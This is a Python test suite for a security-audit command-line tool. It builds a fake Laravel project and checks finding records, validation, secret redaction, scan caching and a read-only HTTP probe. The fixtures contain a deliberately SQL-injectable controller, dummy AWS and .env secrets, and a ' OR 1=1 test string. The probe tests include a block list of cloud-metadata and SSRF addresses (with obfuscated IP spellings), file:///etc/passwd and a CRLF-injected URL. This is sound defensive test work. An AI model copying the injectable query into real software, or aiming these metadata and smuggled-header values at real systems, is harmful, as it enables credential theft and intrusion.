#!/usr/bin/env python3
"""Tests for audit.py (stdlib unittest; run with any Python 3.8+).

Usage: python3 security-audit/tooling/test_audit.py [-v]

They build a tiny Laravel-shaped project in a temporary directory, then exercise the same CLI an agent uses:
modules -> init -> new-finding -> validate -> render -> status -> scan -> diff. No network, no external tools.
"""
import json
import re
import os
import shutil
import stat
import subprocess
import sys
import unittest
import uuid
from pathlib import Path

sys.dont_write_bytecode = True

HERE = Path(__file__).resolve().parent
AUDIT = HERE / "audit.py"
INTAKE_PLACEHOLDER = "_(unanswered)_"


def write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(text)


class AuditCliTest(unittest.TestCase):
    def setUp(self):
        # Use the workspace, not the OS temp dir: Windows sandboxes block writes there.
        # Plain mkdir (not tempfile.mkdtemp) keeps the inherited ACL writable under the sandbox.
        self.root = HERE / ("audit-test-" + uuid.uuid4().hex)
        self.root.mkdir()
        self.proj = self.root / "shop"
        write(self.proj / "composer.json", json.dumps({
            "require": {"php": "^8.2", "laravel/framework": "^11.0"},
            "autoload": {"psr-4": {"App\\": "app/"}},
        }, indent=2))
        write(self.proj / "artisan", "#!/usr/bin/env php\n<?php\n")
        write(self.proj / "public" / "index.php", "<?php\nrequire __DIR__.'/../vendor/autoload.php';\n")
        write(self.proj / "routes" / "web.php",
              "<?php\nuse Illuminate\\Support\\Facades\\Route;\nRoute::get('/users/{id}', [UserController::class, 'show']);\n")
        write(self.proj / "app" / "Http" / "Controllers" / "UserController.php", """<?php
class UserController {
    public function show($request) {
        $id = $_GET['id'];
        $db->query("SELECT * FROM users WHERE id = $id");
    }
}
""")
        write(self.proj / ".env", "APP_NAME=shop\nAPP_KEY=base64:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\nDB_PASSWORD=not-a-real-password\n")
        write(self.proj / "Dockerfile", "FROM php:8.2-apache\n")
        write(self.proj / ".github" / "workflows" / "ci.yml", "name: ci\non: [push]\njobs: {}\n")
        write(self.proj / "config" / "keys.php", "<?php\n$key = 'AKIAABCDEFGHIJKLMNOP';\n")

    def tearDown(self):
        # git objects are read-only on Windows; clear that before deleting the sandbox.
        try:
            for p in self.root.rglob("*"):
                try:
                    os.chmod(p, stat.S_IWRITE)
                except OSError:
                    pass
        except OSError:
            pass
        shutil.rmtree(self.root, ignore_errors=True)

    def run_cli(self, *args, expect=0, cwd=None):
        env = dict(os.environ)
        env["PYTHONIOENCODING"] = "utf-8"
        p = subprocess.run([sys.executable, str(AUDIT)] + [str(a) for a in args],
                           cwd=str(cwd or self.proj), capture_output=True, text=True, env=env, timeout=120,
                           stdin=subprocess.DEVNULL)
        if expect is not None:
            self.assertEqual(p.returncode, expect, "command failed: %s\nstdout:\n%s\nstderr:\n%s" %
                             (" ".join(str(a) for a in args), p.stdout, p.stderr))
        return p

    def init(self):
        return self.run_cli("init", ".", "--mode", "standard")

    def add_finding(self, *extra):
        args = ["new-finding", ".", "--title", "SQL injection in user lookup", "--priority", "P1",
                "--status", "Probable", "--cwe", "CWE-89", "--owasp", "A05",
                "--file", "app/Http/Controllers/UserController.php", "--line", "5",
                "--trace", "UserController.php:4 - $_GET[id] enters",
                "--trace", "UserController.php:5 - interpolated into the query",
                "--refutation", "checked casts, middleware and prepared statements; none apply",
                "--impact", "an attacker can read or modify any user row",
                "--fix", "use a bound parameter"]
        args += list(extra)
        return self.run_cli(*args)

    def load_findings(self):
        return json.loads((self.proj / "security-audit-report" / "findings.json").read_text(encoding="utf-8"))

    def test_modules_detects_stack_and_loads_only_needed_modules(self):
        p = self.run_cli("modules", ".", "--json")
        data = json.loads(p.stdout)
        paths = {m["path"] for m in data["modules"]}
        self.assertIn("languages/php.md", paths)
        self.assertIn("frameworks/laravel.md", paths)
        self.assertIn("07-injection-and-input.md", paths)
        self.assertIn("09-supply-chain-cicd.md", paths)
        self.assertIn("10-infra-server-cloud.md", paths)
        self.assertIn("05-api-security.md", paths)
        self.assertNotIn("languages/ruby-rails.md", paths)
        for m in data["modules"]:
            self.assertTrue(Path(m["abs"]).is_file(), m["abs"])

    def test_init_is_idempotent_and_preserves_findings(self):
        self.init()
        report = self.proj / "security-audit-report"
        for name in ["findings.json", "inventory.json", "inventory.md", "coverage.md", "REPORT.md",
                     "threat-model.md", ".audit-state.json", "raw", "findings"]:
            self.assertTrue((report / name).exists(), name)
        self.add_finding()
        self.init()  # must not delete the recorded work
        self.assertEqual(len(self.load_findings()["findings"]), 1)

    def test_init_refuses_to_overwrite_invalid_findings_json(self):
        report = self.proj / "security-audit-report"
        report.mkdir()
        bad = report / "findings.json"
        bad.write_text("{ not json", encoding="utf-8")
        p = self.run_cli("init", ".", expect=1)
        self.assertIn("not valid JSON", p.stderr)
        self.assertEqual(bad.read_text(encoding="utf-8"), "{ not json")

    def test_new_finding_ids_and_rendered_markdown(self):
        self.init()
        self.add_finding()
        p = self.run_cli("new-finding", ".", "--title", "Open redirect", "--priority", "P2",
                         "--cwe", "CWE-601", "--file", "routes/web.php", "--line", "2",
                         "--trace", "routes/web.php:2 - next parameter", "--impact", "phishing",
                         "--fix", "allowlist the target")
        self.assertIn("F-002", p.stdout)
        data = self.load_findings()
        self.assertEqual([f["id"] for f in data["findings"]], ["F-001", "F-002"])
        md = (self.proj / "security-audit-report" / "findings" / "F-001.md").read_text(encoding="utf-8")
        self.assertIn("Source → sink trace", md)
        self.assertIn("UserController.php:5", md)

    def test_validate_passes_good_finding_and_render_updates_report(self):
        self.init()
        self.add_finding()
        p = self.run_cli("validate", ".")
        self.assertIn("PASS", p.stdout)
        self.run_cli("render", ".")
        report = (self.proj / "security-audit-report" / "REPORT.md").read_text(encoding="utf-8")
        self.assertIn("SQL injection in user lookup", report)
        self.assertIn("F-001", report)
        # after render, the staleness warning must be gone
        p = self.run_cli("validate", ".", "--json")
        data = json.loads(p.stdout)
        self.assertFalse(any("older than findings.json" in w for w in data["warnings"]))

    def test_validate_rejects_bad_line_and_missing_trace(self):
        self.init()
        self.add_finding()
        fp = self.proj / "security-audit-report" / "findings.json"
        data = self.load_findings()
        data["findings"][0]["locations"][0]["line"] = 999
        fp.write_text(json.dumps(data), encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("out of range", p.stdout)
        data = self.load_findings()
        data["findings"][0]["locations"][0]["line"] = 5
        del data["findings"][0]["trace"]
        fp.write_text(json.dumps(data), encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("trace", p.stdout)

    def test_validate_rejects_non_object_findings_file(self):
        report = self.proj / "security-audit-report"
        report.mkdir()
        (report / "findings.json").write_text("[]", encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("top level", p.stdout)

    def test_validate_rejects_unredacted_secret_and_traversal(self):
        self.init()
        self.add_finding("--poc", "curl -H 'Authorization: AKIAABCDEFGHIJKLMNOP'")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("unredacted", p.stdout)
        data = self.load_findings()
        data["findings"][0]["poc"] = "static analysis only"
        data["findings"][0]["locations"][0]["file"] = "../outside.php"
        (self.proj / "security-audit-report" / "findings.json").write_text(json.dumps(data), encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("outside the target", p.stdout)

    def test_validate_rejects_duplicate_ids(self):
        self.init()
        self.add_finding()
        data = self.load_findings()
        data["findings"].append(dict(data["findings"][0]))
        (self.proj / "security-audit-report" / "findings.json").write_text(json.dumps(data), encoding="utf-8")
        p = self.run_cli("validate", ".", expect=1)
        self.assertIn("duplicate finding id", p.stdout)

    def test_native_scan_redacts_secrets_and_writes_ledger(self):
        self.init()
        self.run_cli("scan", ".", "--native-only", "--offline")
        raw = self.proj / "security-audit-report" / "raw"
        for name in ["_tools.tsv", "_scan.json", "grep-secret-patterns.txt", "grep-dangerous-sinks.txt", "inventory.txt"]:
            self.assertTrue((raw / name).exists(), name)
        secrets = (raw / "grep-secret-patterns.txt").read_text(encoding="utf-8")
        self.assertNotIn("AKIAABCDEFGHIJKLMNOP", secrets)
        self.assertIn("AKIA...OP", secrets)
        scan = json.loads((raw / "_scan.json").read_text(encoding="utf-8"))
        self.assertGreater(scan["files"], 0)

    def test_scan_updates_coverage_tool_table(self):
        self.init()
        self.run_cli("scan", ".", "--native-only", "--offline", "--update-coverage")
        coverage = (self.proj / "security-audit-report" / "coverage.md").read_text(encoding="utf-8")
        self.assertIn("native-grep", coverage)

    def test_playbook_hints_are_deterministic_and_track_done_commands(self):
        self.init()
        plan = json.loads(self.run_cli("scan", ".", "--plan", "--json").stdout)
        ids = [h["id"] for h in plan["playbook"]]
        for expected in ("containers", "ci-cd", "secret-files"):
            self.assertIn(expected, ids)
        self.assertNotIn("dependencies", ids)  # composer.json without a lockfile
        self.assertNotIn("file-uploads", ids)  # no upload code in the fixture
        containers = next(h for h in plan["playbook"] if h["id"] == "containers")
        self.assertEqual(containers["evidence"], ["Dockerfile"])
        self.assertTrue(all(t["consent"] for t in containers["tools"]))
        again = json.loads(self.run_cli("scan", ".", "--plan", "--json").stdout)["playbook"]
        self.assertEqual(again, plan["playbook"])
        write(self.proj / "composer.lock", json.dumps({"packages": [{"name": "monolog/monolog", "version": "2.0.0"}]}))
        hints = {h["id"]: h for h in json.loads(self.run_cli("status", ".", "--json").stdout)["playbook"]}
        cmds = hints["dependencies"]["commands"]
        self.assertEqual([(c["consent"], c["done"]) for c in cmds], [(False, False), (True, False)])
        self.run_cli("deps", ".")
        hints = {h["id"]: h for h in json.loads(self.run_cli("status", ".", "--json").stdout)["playbook"]}
        self.assertEqual([c["done"] for c in hints["dependencies"]["commands"]], [True, False])

    def start_http(self, headers):
        import http.server
        import threading
        hits = []

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                hits.append(dict(self.headers))
                self.send_response(200)
                for k, v in headers(self.headers):
                    self.send_header(k, v)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *a):
                pass

        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        return "http://127.0.0.1:%d/app" % srv.server_address[1], hits

    def test_probe_needs_authorisation_and_a_safe_url(self):
        url, hits = self.start_http(lambda h: [])
        p = self.run_cli("probe", ".", "--authorized-url", url, expect=2)
        self.assertIn("--yes", p.stderr)
        self.assertEqual(hits, [])  # nothing was sent
        self.assertFalse((self.proj / "security-audit-report" / "raw" / "_probe_consent.json").exists())
        for bad in ("ftp://127.0.0.1/", "http://user:pw@127.0.0.1/", "http:///nohost", "file:///etc/passwd",
                    "https://127.0.0.1/#frag", "http://127.0.0.1/\r\nX-Test: 1"):
            self.run_cli("probe", ".", "--authorized-url", bad, "--yes", expect=2)
        self.assertEqual(hits, [])
        # an unreachable target yields "untested", never a pass/fail about headers or TLS
        import socket
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            closed = s.getsockname()[1]
        for scheme in ("http", "https"):
            self.run_cli("probe", ".", "--authorized-url", "%s://127.0.0.1:%d/" % (scheme, closed), "--yes",
                         "--timeout", "3")
            rec = json.loads((self.proj / "security-audit-report" / "probe.json").read_text(encoding="utf-8"))
            self.assertEqual({c["result"] for c in rec["checks"]}, {"untested"}, rec["checks"])

    def test_probe_refuses_link_local_and_cloud_metadata_before_any_socket(self):
        sys.path.insert(0, str(HERE))
        try:
            import audit
        finally:
            sys.path.pop(0)
        import socket
        opened = []
        real_conn = socket.create_connection
        def no_conn(*a, **k):
            opened.append(a)
            raise AssertionError("socket opened")
        socket.create_connection = no_conn
        self.addCleanup(setattr, socket, "create_connection", real_conn)
        for url in ("http://169.254.169.254/latest/meta-data/", "https://169.254.170.2/", "http://100.100.100.200/",
                    "http://[fd00:ec2::254]/", "http://[fe80::1]/", "http://[::ffff:169.254.169.254]/",
                    "http://metadata.google.internal/computeMetadata/v1/", "http://METADATA.google.internal./",
                    "http://168.63.129.16/", "http://0.0.0.0/"):
            u, err = audit.validate_probe_url(url)
            self.assertIsNone(u, url)
            self.assertIn("allow-link-local", err, url)
            self.assertIsNotNone(audit.validate_probe_url(url, allow_link_local=True)[0], url)
        # legacy numeric spellings of the metadata IP are caught without any lookup
        for spelled in ("2852039166", "0xA9FEA9FE", "0251.0376.0251.0376", "169.254.43518"):
            self.assertIn("169.254.169.254", audit.probe_host_block_reason(spelled), spelled)
        self.assertEqual(audit.probe_host_block_reason("deadbeef.example"), "")
        self.assertEqual(audit.probe_host_block_reason("127.0.0.1", resolve=True), "")
        self.assertEqual(audit.validate_probe_url("https://staging.example.com/")[1], "")
        self.assertEqual(opened, [])
        report = self.proj / "security-audit-report"
        for url in ("http://169.254.169.254/latest/meta-data/", "http://2852039166/"):
            p = self.run_cli("probe", ".", "--authorized-url", url, "--yes", "--timeout", "1", expect=2)
            self.assertIn("--allow-link-local", p.stderr)
            self.assertFalse((report / "raw" / "_probe_consent.json").exists())
            self.assertFalse((report / "probe.json").exists())

    def test_probe_reports_header_candidates_without_storing_cookie_values(self):
        def headers(req):
            return [("Set-Cookie", "sid=supersecretvalue123; Path=/"),
                    ("Set-Cookie", "csrf=tok999; Path=/; SameSite=Lax; HttpOnly"),
                    ("Access-Control-Allow-Origin", req.get("Origin", "")),
                    ("Access-Control-Allow-Credentials", "true"),
                    ("Server", "nginx/1.18.0"), ("X-Content-Type-Options", "nosniff")]
        url, hits = self.start_http(headers)
        p = self.run_cli("probe", ".", "--authorized-url", url, "--yes", "--authorized-by", "owner (chat)",
                         "--window", "today", "--json")
        rec_stdout = json.loads(p.stdout)
        self.assertEqual(rec_stdout["requests"], 1)
        self.assertEqual(len(hits), 1)  # exactly one GET for an http:// URL
        self.assertIn("read-only", hits[0].get("User-Agent", ""))
        report = self.proj / "security-audit-report"
        rec = json.loads((report / "probe.json").read_text(encoding="utf-8"))
        res = {c["id"]: c for c in rec["checks"]}
        self.assertEqual(res["csp"]["result"], "fail")
        self.assertEqual((res["cors"]["result"], res["cors"]["cwe"]), ("fail", "CWE-942"))
        self.assertIn("credentials", res["cors"]["detail"])
        self.assertEqual(res["version-disclosure"]["result"], "warn")
        self.assertEqual(res["hsts"]["result"], "n/a")
        self.assertEqual(res["nosniff"]["result"], "pass")
        self.assertEqual(res["cookie:sid"]["result"], "warn")  # no HttpOnly / SameSite (http, so Secure n/a)
        self.assertEqual(res["cookie:csrf"]["result"], "pass")
        self.assertEqual(rec["requests"], 1)
        consent = json.loads((report / "raw" / "_probe_consent.json").read_text(encoding="utf-8"))
        self.assertEqual(consent["authorized_by"], "owner (chat)")
        for f in (report / "probe.json", report / "probe.md"):
            text = f.read_text(encoding="utf-8")
            self.assertNotIn("supersecretvalue123", text)
            self.assertNotIn("tok999", text)
        self.assertIn("candidates", (report / "probe.md").read_text(encoding="utf-8"))

    def test_probe_analysis_of_tls_and_strong_headers(self):
        sys.path.insert(0, str(HERE))
        try:
            import audit
        finally:
            sys.path.pop(0)
        tls = {"checked": True, "verified": False, "verify_error": "self-signed certificate",
               "version": "TLSv1.2", "legacy_accepted": "TLSv1"}
        http = {"status": 200, "headers": [
            ("Strict-Transport-Security", "max-age=63072000; includeSubDomains"),
            ("Content-Security-Policy", "default-src 'self'; script-src 'self' 'nonce-abc'; object-src 'none'; "
                                        "base-uri 'none'; frame-ancestors 'none'"),
            ("X-Content-Type-Options", "nosniff"), ("Referrer-Policy", "no-referrer")],
            "cookies": [audit.parse_set_cookie("sid=x; Secure; HttpOnly; SameSite=Strict"),
                        audit.parse_set_cookie("pref=y; SameSite=None")]}
        res = {c["id"]: c for c in audit.analyse_probe("https", tls, http, {"status": 200, "location": ""})}
        self.assertEqual((res["tls-certificate"]["result"], res["tls-certificate"]["cwe"]), ("fail", "CWE-295"))
        self.assertEqual(res["tls-version"]["result"], "pass")
        self.assertEqual(res["tls-legacy"]["result"], "fail")
        self.assertEqual(res["http-redirect"]["result"], "fail")
        for ok in ("hsts", "csp", "framing", "nosniff", "cors", "cookie:sid"):
            self.assertEqual(res[ok]["result"], "pass", res[ok])
        self.assertEqual((res["cookie:pref"]["result"], res["cookie:pref"]["cwe"]), ("fail", "CWE-614"))
        weak = audit.analyse_probe("https", {"checked": True, "verified": True, "version": "TLSv1.3",
                                             "legacy_accepted": False}, {"status": 200, "headers": [
            ("Content-Security-Policy", "script-src * 'unsafe-inline' 'unsafe-eval'"),
            ("Strict-Transport-Security", "max-age=300")], "cookies": []},
            {"status": 301, "location": "https://example.test/"})
        res = {c["id"]: c for c in weak}
        self.assertEqual(res["csp"]["result"], "warn")
        self.assertIn("'unsafe-inline'", res["csp"]["detail"])
        self.assertEqual(res["hsts"]["result"], "warn")
        self.assertEqual(res["http-redirect"]["result"], "pass")
        self.assertEqual(res["tls-legacy"]["result"], "pass")

    def fake_tool(self, name, code, out=None):
        return {"name": name, "cmd": [sys.executable, "-c", code], "out": out or (name + ".json"),
                "version_cmd": [sys.executable], "network": False, "needs_git": False, "note": "fake",
                "stdout_out": True}

    def import_audit(self):
        sys.path.insert(0, str(HERE))
        import audit
        sys.path.pop(0)
        return audit

    def test_scanner_failures_are_classified_not_reported_clean(self):
        audit = self.import_audit()
        raw = self.root / "raw"
        raw.mkdir()
        cases = {
            "ok": ("import json; print(json.dumps({'results': []}))", "ok", "ran"),
            "hits": ("import json,sys; print(json.dumps({'results': [1]})); sys.exit(1)", "findings", "ran"),
            "nocfg": ("import sys; sys.stderr.write('Error: config file not found: .tool.yml\\n'); sys.exit(2)",
                      "missing-config", "failed"),
            "boom": ("import sys; sys.stderr.write('segfault-ish\\n'); sys.exit(3)", "nonzero-exit", "failed"),
        }
        for name, (code, cls, prefix) in cases.items():
            row = audit.run_tool(self.fake_tool(name, code), self.proj, raw, 60)
            self.assertEqual(row["class"], cls, row)
            self.assertTrue(row["result"].startswith(prefix), row)
        missing = dict(self.fake_tool("gone", ""), cmd=["definitely-not-a-scanner-xyz"])
        self.assertEqual(audit.run_tool(missing, self.proj, raw, 60)["class"], "not-installed")
        # output is redacted as soon as the tool finishes
        audit.run_tool(self.fake_tool("leaky", "print('{\"k\": \"AKIAABCDEFGHIJKLMNOP\"}')"), self.proj, raw, 60)
        self.assertNotIn("AKIAABCDEFGHIJKLMNOP", (raw / "leaky.json").read_text(encoding="utf-8"))

    def test_scanner_timeout_kills_process_tree_and_keeps_partial_output(self):
        import time as _time
        audit = self.import_audit()
        raw = self.root / "raw"
        raw.mkdir()
        marker = self.root / "grandchild-survived"
        code = ("import subprocess,sys,time; print('partial-line', flush=True); "
                "subprocess.Popen([sys.executable,'-c',\"import time;time.sleep(4);open(%r,'w').write('x')\"]); "
                "time.sleep(60)" % str(marker))
        started = _time.time()
        row = audit.run_tool(self.fake_tool("hang", code, out="hang.txt"), self.proj, raw, 2)
        self.assertLess(_time.time() - started, 30)
        self.assertEqual(row["class"], "timeout")
        self.assertTrue(row["partial"])
        self.assertIn("timeout after 2s (partial output kept)", row["result"])
        self.assertIn("partial-line", (raw / "hang.txt").read_text(encoding="utf-8"))
        _time.sleep(6)
        self.assertFalse(marker.exists(), "the grandchild process outlived the timeout")

    def test_scanner_cache_replays_same_inputs_and_invalidates_on_change(self):
        audit = self.import_audit()
        raw = self.root / "raw"
        raw.mkdir()
        counter = self.root / "runs.txt"
        code = ("import json; f=open(%r,'a'); f.write('x'); f.close(); "
                "print(json.dumps({'key': 'AKIAABCDEFGHIJKLMNOP', 'n': 1}))" % str(counter))
        spec = self.fake_tool("counted", code)
        cache = {"files_sha256": audit.target_fingerprint(self.proj), "max_age_h": 24}
        row = audit.run_tool_cached(spec, self.proj, raw, 60, cache)
        self.assertEqual((row["class"], row["cache"]), ("ok", "stored"))
        (raw / "counted.json").unlink()
        row = audit.run_tool_cached(spec, self.proj, raw, 60, cache)
        self.assertEqual((row["class"], row["cache"]), ("cached", "hit"))
        self.assertTrue(row["result"].startswith("ran (cached ok result"))
        self.assertEqual(counter.read_text(), "x")  # not executed again
        self.assertTrue((raw / "counted.json").is_file())  # output restored
        for cached in (raw / "_cache").rglob("*.json"):
            self.assertNotIn("AKIAABCDEFGHIJKLMNOP", cached.read_text(encoding="utf-8"))
        index = json.loads((raw / "_cache.json").read_text(encoding="utf-8"))
        entry = next(iter(index["entries"].values()))
        self.assertEqual(entry["target_files_sha256"], cache["files_sha256"])
        # report output never changes the fingerprint; a source edit does
        (self.proj / "security-audit-report").mkdir(exist_ok=True)
        (self.proj / "security-audit-report" / "x.md").write_text("noise", encoding="utf-8")
        self.assertEqual(audit.target_fingerprint(self.proj), cache["files_sha256"])
        write(self.proj / "routes" / "web.php", "<?php\n// changed\n")
        cache2 = {"files_sha256": audit.target_fingerprint(self.proj), "max_age_h": 24}
        self.assertNotEqual(cache2["files_sha256"], cache["files_sha256"])
        self.assertEqual(audit.run_tool_cached(spec, self.proj, raw, 60, cache2)["cache"], "stored")
        self.assertEqual(counter.read_text(), "xx")
        # expired entries and --no-cache (cache=None) run the tool again
        self.assertEqual(audit.run_tool_cached(spec, self.proj, raw, 60, dict(cache2, max_age_h=0))["cache"], "stored")
        self.assertNotIn("cache", audit.run_tool_cached(spec, self.proj, raw, 60, None))
        self.assertEqual(counter.read_text(), "xxxx")
        # failures are never cached
        bad = self.fake_tool("bad", "import sys; sys.exit(3)")
        self.assertEqual(audit.run_tool_cached(bad, self.proj, raw, 60, cache2)["cache"], "miss")
        self.assertEqual(audit.run_tool_cached(bad, self.proj, raw, 60, cache2)["class"], "nonzero-exit")

    def test_scan_ledger_columns_and_timeout_flag_validation(self):
        self.init()
        p = self.run_cli("scan", ".", "--tool-timeout", "semgrep", expect=2)
        self.assertIn("ID=SECONDS", p.stderr)
        self.run_cli("scan", ".", "--native-only")
        header = (self.proj / "security-audit-report" / "raw" / "_tools.tsv").read_text(encoding="utf-8").splitlines()[0]
        self.assertEqual(header.split("\t"), ["tool", "result", "version", "output", "note", "class", "exit_code",
                                              "duration_s", "cache"])
        scan = json.loads((self.proj / "security-audit-report" / "raw" / "_scan.json").read_text(encoding="utf-8"))
        self.assertEqual(scan["failed"], [])
        self.assertIn("cache", scan)

    def cov_path(self):
        return self.proj / "security-audit-report" / "coverage.json"

    def load_cov(self):
        data = json.loads(self.cov_path().read_text(encoding="utf-8"))
        return data, {c["path"]: c for c in data["components"]}

    def test_coverage_json_is_source_of_truth_and_renders_markdown(self):
        self.init()
        data, rows = self.load_cov()
        self.assertEqual(data["schema"], "security-audit-coverage/1")
        self.assertIn("routes/web.php", rows)
        self.assertTrue(all(c["status"] == "not-reviewed" and c["reason"] == "" for c in data["components"]))
        self.run_cli("coverage", ".", "--set", "./routes/web.php", "--status", "full", "--reviewer", "verifier", "--pass", "B")
        # not-reviewed / out-of-scope without a reason is refused
        p = self.run_cli("coverage", ".", "--set", "composer.json", "--status", "out-of-scope", expect=2)
        self.assertIn("needs --reason", p.stderr)
        self.run_cli("coverage", ".", "--set", "docs/legacy", "--status", "out of scope", "--reason", "dead code")
        _, rows = self.load_cov()
        self.assertEqual((rows["routes/web.php"]["status"], rows["routes/web.php"]["reviewer"], rows["routes/web.php"]["pass"]), ("full", "verifier", "B"))
        self.assertEqual(rows["docs/legacy"]["status"], "out-of-scope")  # spaces normalised, new row added
        md = (self.proj / "security-audit-report" / "coverage.md").read_text(encoding="utf-8")
        self.assertRegex(md, r"\| `routes/web\.php` \|[^\n]*\| full \| - \| verifier \| B \|")
        self.assertIn("| `docs/legacy` |", md)
        # init again keeps the auditor's statuses
        self.init()
        _, rows = self.load_cov()
        self.assertEqual(rows["routes/web.php"]["status"], "full")
        status = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertEqual(status["coverage"]["full"], 1)
        self.assertEqual(status["coverage"]["source"], "coverage.json")

    def test_validate_strict_blocks_unexplained_or_missing_coverage(self):
        self.init()
        self.add_finding()
        self.run_cli("render", ".")
        p = self.run_cli("validate", ".", "--json")
        warnings = json.loads(p.stdout)["warnings"]
        self.assertTrue(any("without a reason" in w for w in warnings), warnings)
        p = self.run_cli("validate", ".", "--strict", expect=1)
        self.assertIn("VERDICT: FAIL", p.stdout)
        data, _ = self.load_cov()
        data["components"][0]["status"] = "looked at it"
        self.cov_path().write_text(json.dumps(data), encoding="utf-8")
        p = self.run_cli("validate", ".", "--json", expect=1)
        self.assertTrue(any("no valid status" in e for e in json.loads(p.stdout)["errors"]))

    def test_coverage_md_hand_edits_are_imported_not_lost(self):
        self.init()
        report = self.proj / "security-audit-report"
        md = report / "coverage.md"
        text = md.read_text(encoding="utf-8")
        text = re.sub(r"(\| `routes/web\.php` \|[^|]*\|[^|]*\|) not reviewed \| - \|", r"\1 skimmed | probed controllers |", text)
        self.assertIn("skimmed | probed controllers", text)
        md.write_text(text, encoding="utf-8")
        later = self.cov_path().stat().st_mtime + 10
        os.utime(md, (later, later))
        self.run_cli("render", ".")
        _, rows = self.load_cov()
        self.assertEqual((rows["routes/web.php"]["status"], rows["routes/web.php"]["reason"]), ("skimmed", "probed controllers"))
        self.assertIn("skimmed | probed controllers", md.read_text(encoding="utf-8"))

    def test_legacy_coverage_md_is_migrated(self):
        self.init()
        report = self.proj / "security-audit-report"
        self.cov_path().unlink()
        legacy = ("# Coverage ledger\n\n| Path / component | Entry points | Risk rank | Status | Reason / notes |\n"
                  "|---|---|---|---|---|\n| `app/` | - | critical | full | read every controller |\n"
                  "| `routes/` | 1 | high | not reviewed | out of time |\n\n## Tool coverage\n")
        (report / "coverage.md").write_text(legacy, encoding="utf-8")
        status = json.loads(self.run_cli("status", ".", "--json").stdout)
        self.assertEqual(status["coverage"]["source"], "coverage.md")
        self.assertTrue(any("migrate" in s for s in status["next"]))
        self.run_cli("coverage", ".")
        _, rows = self.load_cov()
        self.assertEqual(rows["app/"]["status"], "full")
        self.assertEqual((rows["routes/"]["status"], rows["routes/"]["reason"]), ("not-reviewed", "out of time"))
        md = (report / "coverage.md").read_text(encoding="utf-8")
        self.assertIn("<!-- components:start -->", md)
        self.assertIn("## Tool coverage", md)

    def test_reject_keeps_refuted_candidates_and_flags_stale_ones(self):
        self.init()
        ctrl = "app/Http/Controllers/UserController.php"
        p = self.run_cli("reject", ".", "--candidate", "SQL built from request", "--file", ctrl, expect=2)
        self.assertIn("required", p.stderr)  # no reason, no record
        self.run_cli("reject", ".", "--candidate", "x", "--file", ctrl, "--line", "99", "--reason", "y" * 12, expect=2)
        self.run_cli("reject", ".", "--candidate", "SQL built from request", "--file", ctrl, "--line", "5",
                     "--rule", "dangerous-sink:sql-string-build", "--cwe", "CWE-89",
                     "--reason", "id is cast with (int) in middleware", "--reviewer", "verifier")
        p = self.run_cli("reject", ".", "--candidate", "SQL built from request", "--file", ctrl, "--line", "5",
                         "--rule", "dangerous-sink:sql-string-build", "--reason", "again")
        self.assertIn("already records", p.stdout)
        data = self.load_findings()
        self.assertEqual(len(data["rejected"]), 1)
        r = data["rejected"][0]
        self.assertEqual((r["id"], r["line"], r["reviewer"]), ("R-001", 5, "verifier"))
        self.assertIn("SELECT", r["snippet"])
        self.assertIn("R-001", self.run_cli("reject", ".", "--list").stdout)
        # a finding at the refuted location gets a note and a validate warning unless it explains itself
        p = self.add_finding()
        self.assertIn("R-001", p.stderr)
        w = json.loads(self.run_cli("validate", ".", "--json").stdout)["warnings"]
        self.assertTrue(any("same location" in x for x in w), w)
        # the code changed after the refutation -> stale warning
        src = self.proj / ctrl
        src.write_text(src.read_text(encoding="utf-8").replace("SELECT * FROM users", "SELECT name FROM users"),
                       encoding="utf-8")
        w = json.loads(self.run_cli("validate", ".", "--json", expect=None).stdout)["warnings"]
        self.assertTrue(any("R-001" in x and "changed since it was refuted" in x for x in w), w)
        self.run_cli("render", ".")
        report = (self.proj / "security-audit-report" / "REPORT.md").read_text(encoding="utf-8")
        self.assertIn("Appendix C — Refuted candidates", report)
        self.assertIn("id is cast with (int) in middleware", report)
        self.assertEqual(json.loads(self.run_cli("status", ".", "--json").stdout)["rejected"], 1)

    def test_fix_patch_must_apply_and_is_rechecked_by_validate(self):
        self.init()
        good = self.root / "fix.diff"
        write(good, "diff --git a/app/Http/Controllers/UserController.php b/app/Http/Controllers/UserController.php\n"
                    "--- a/app/Http/Controllers/UserController.php\n"
                    "+++ b/app/Http/Controllers/UserController.php\n"
                    "@@ -3,4 +3,4 @@ class UserController {\n"
                    "     public function show($request) {\n"
                    "         $id = $_GET['id'];\n"
                    "-        $db->query(\"SELECT * FROM users WHERE id = $id\");\n"
                    "+        $db->prepare(\"SELECT * FROM users WHERE id = ?\")->execute([$id]);\n"
                    "     }\n")
        hallucinated = self.root / "bad.diff"
        write(hallucinated, good.read_text(encoding="utf-8").replace("$id = $_GET['id'];", "$id = $req->id;"))
        escape = self.root / "escape.diff"
        write(escape, "--- a/../outside.php\n+++ b/../outside.php\n@@ -1 +1 @@\n-x\n+y\n")
        leak = self.root / "leak.diff"
        write(leak, "--- a/config/keys.php\n+++ b/config/keys.php\n@@ -1,2 +1,2 @@\n <?php\n"
                    "-$key = 'AKIAABCDEFGHIJKLMNOP';\n+$key = getenv('CLOUD_KEY');\n")

        # rejected diffs record nothing
        for bad, why in ((hallucinated, "does not match the audited code"), (escape, "unsafe path"),
                         (leak, "unredacted aws-access-key")):
            p = self.run_cli(*self._finding_args("--patch", str(bad)), expect=2)
            self.assertIn(why, p.stderr)
        self.assertEqual(self.load_findings().get("findings"), [])

        # a clean diff is copied, shown in the finding and checked by validate
        p = self.add_finding("--patch", str(good), "--regression-test",
                             "tests/UserLookupTest.php fails with ' OR 1=1 before, passes after")
        self.assertIn("applies cleanly", p.stdout)
